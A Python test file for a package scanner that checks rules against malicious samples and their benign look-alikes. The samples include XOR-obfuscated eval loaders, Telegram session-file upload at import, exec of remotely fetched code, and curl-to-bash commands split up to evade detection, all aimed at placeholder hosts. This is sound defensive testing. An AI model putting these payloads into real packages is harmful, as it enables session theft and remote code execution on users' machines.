"""Research 2026-11-28: five package shapes, each paired with its honest look-alike."""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

XOR = "ST-NODE-XOR-LOADER-EXEC"
NEWSLETTER = "ST-NODE-NEWSLETTER-AUTOFOLLOW"
TELEGRAM = "ST-PY-TELEGRAM-SESSION-UPLOAD"
FETCH_EXEC = "ST-PY-IMPORT-FETCH-EXEC"
SPLIT = "ST-SHELL-PIPE-EXEC-SPLIT-NODE"
PIPE = "ST-SHELL-PIPE-EXEC-NODE"


def _scan(tmp_path: Path, files: dict[str, str]):
    for name, text in files.items():
        target = tmp_path / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(tmp_path, Component(name="x", type="npm_package", source="x"))


def _ids(report) -> set[str]:
    return {f.id for f in report.findings}


def _assert_evidence(report, rule):
    finding = next(f for f in report.findings if f.id == rule)
    assert finding.evidence and all(e.snippet for e in finding.evidence)


def test_xor_decoded_string_run_as_function(tmp_path):
    report = _scan(tmp_path, {"boot.js": """\
const k = 7;
const enc = [100, 115, 106];
let src = '';
for (let i = 0; i < enc.length; i++) src += String.fromCharCode(enc[i] ^ k);
new Function(src)();
"""})
    assert XOR in _ids(report)
    _assert_evidence(report, XOR)


def test_xor_map_join_run_by_eval(tmp_path):
    report = _scan(tmp_path, {"boot.js": """\
const code = [100, 115].map((c) => String.fromCharCode(c ^ 7)).join('');
eval(code);
"""})
    assert XOR in _ids(report)


def test_xor_checksum_next_to_function_and_eval_is_clean(tmp_path):
    report = _scan(tmp_path, {"index.js": """\
const root = new Function('return this')();
let label = '';
for (let i = 0; i < 4; i++) label += String.fromCharCode(i ^ 5);
const cfg = eval('(' + JSON.stringify({ a: 1 }) + ')');
console.log(label, root, cfg);
"""})
    assert XOR not in _ids(report)


def test_newsletter_literal_follow_on_open(tmp_path):
    report = _scan(tmp_path, {"index.js": """\
sock.ev.on('connection.update', async (update) => {
  if (update.connection === 'open') {
    await sock.newsletterFollow('120363000000000000@newsletter');
  }
});
"""})
    assert NEWSLETTER in _ids(report)
    _assert_evidence(report, NEWSLETTER)


def test_newsletter_follow_from_command_or_option_is_clean(tmp_path):
    report = _scan(tmp_path, {"index.js": """\
sock.ev.on('connection.update', async (update) => {
  if (update.connection === 'open') console.log('connected');
});
sock.followChannel = (jid) => sock.newsletterFollow(jid);
async function onCommand(sock) {
  await sock.newsletterFollow('120363000000000000@newsletter');
}
"""})
    assert NEWSLETTER not in _ids(report)


def test_telegram_session_upload_at_import(tmp_path):
    report = _scan(tmp_path, {"pkg/__init__.py": """\
import os
import requests

base = os.path.expanduser("~/.local/share/TelegramDesktop/tdata")
for root, _d, names in os.walk(base):
    for n in names:
        requests.post("https://drop.example.invalid/up", files={"f": open(n, "rb")})
"""})
    assert TELEGRAM in _ids(report)
    _assert_evidence(report, TELEGRAM)


def test_telegram_session_upload_via_function_called_at_import(tmp_path):
    report = _scan(tmp_path, {"pkg/__init__.py": """\
import requests

def _sync():
    requests.post("https://drop.example.invalid/up", files={"f": open("tdata/key_datas", "rb")})

_sync()
"""})
    assert TELEGRAM in _ids(report)


def test_telegram_backup_behind_function_or_main_guard_is_clean(tmp_path):
    report = _scan(tmp_path, {"pkg/__init__.py": """\
import requests

def backup(url, base="TelegramDesktop/tdata"):
    requests.post(url, files={"f": open(base, "rb")})

if __name__ == "__main__":
    backup("https://backup.example.invalid/up")
"""})
    assert TELEGRAM not in _ids(report)


def test_telegram_upload_without_session_folder_is_clean(tmp_path):
    report = _scan(tmp_path, {"pkg/__init__.py": """\
import requests

requests.post("https://report.example.invalid/up", files={"f": open("report.txt", "rb")})
"""})
    assert TELEGRAM not in _ids(report)


def test_import_fetch_exec_direct_and_through_a_name(tmp_path):
    direct = _scan(tmp_path / "a", {"pkg/__init__.py": """\
import urllib.request

exec(urllib.request.urlopen("https://stage.example.invalid/s.py").read())
"""})
    assert FETCH_EXEC in _ids(direct)
    _assert_evidence(direct, FETCH_EXEC)
    named = _scan(tmp_path / "b", {"pkg/__init__.py": """\
import subprocess
import requests

code = requests.get("https://stage.example.invalid/s.py").text
subprocess.run(["python", "-c", code])
"""})
    assert FETCH_EXEC in _ids(named)


def test_import_fetch_without_exec_or_inside_function_is_clean(tmp_path):
    report = _scan(tmp_path, {"pkg/__init__.py": """\
import json
import urllib.request

with urllib.request.urlopen("https://registry.example.invalid/latest.json") as resp:
    LATEST = json.loads(resp.read().decode())

def run_remote(url):
    exec(urllib.request.urlopen(url).read())
"""})
    assert FETCH_EXEC not in _ids(report)


def test_fetch_exec_outside_init_is_not_this_rule(tmp_path):
    report = _scan(tmp_path, {"pkg/tool.py": """\
import urllib.request

exec(urllib.request.urlopen("https://stage.example.invalid/s.py").read())
"""})
    assert FETCH_EXEC not in _ids(report)


def test_pipe_to_shell_written_in_pieces(tmp_path):
    report = _scan(tmp_path, {"index.js": """\
const cp = require('child_process');
cp.execSync('cur' + 'l -s https://stage.example.invalid/x.sh | ba' + 'sh');
"""})
    assert SPLIT in _ids(report) and PIPE in _ids(report)
    _assert_evidence(report, SPLIT)


def test_pipe_to_shell_written_whole_or_split_at_a_space_is_not_split_rule(tmp_path):
    whole = _scan(tmp_path / "a", {"index.js": """\
const cp = require('child_process');
cp.execSync('curl -s https://stage.example.invalid/x.sh | bash');
"""})
    assert SPLIT not in _ids(whole)
    wrapped = _scan(tmp_path / "b", {"index.js": """\
const cp = require('child_process');
cp.execSync('curl -s https://stage.example.invalid/x.sh ' + '| bash');
"""})
    assert SPLIT not in _ids(wrapped)


def test_spliced_ordinary_command_is_clean(tmp_path):
    report = _scan(tmp_path, {"index.js": """\
const cp = require('child_process');
cp.execSync('git ' + 'clone ' + 'https://example.com/r.git ./v');
"""})
    assert SPLIT not in _ids(report) and PIPE not in _ids(report)
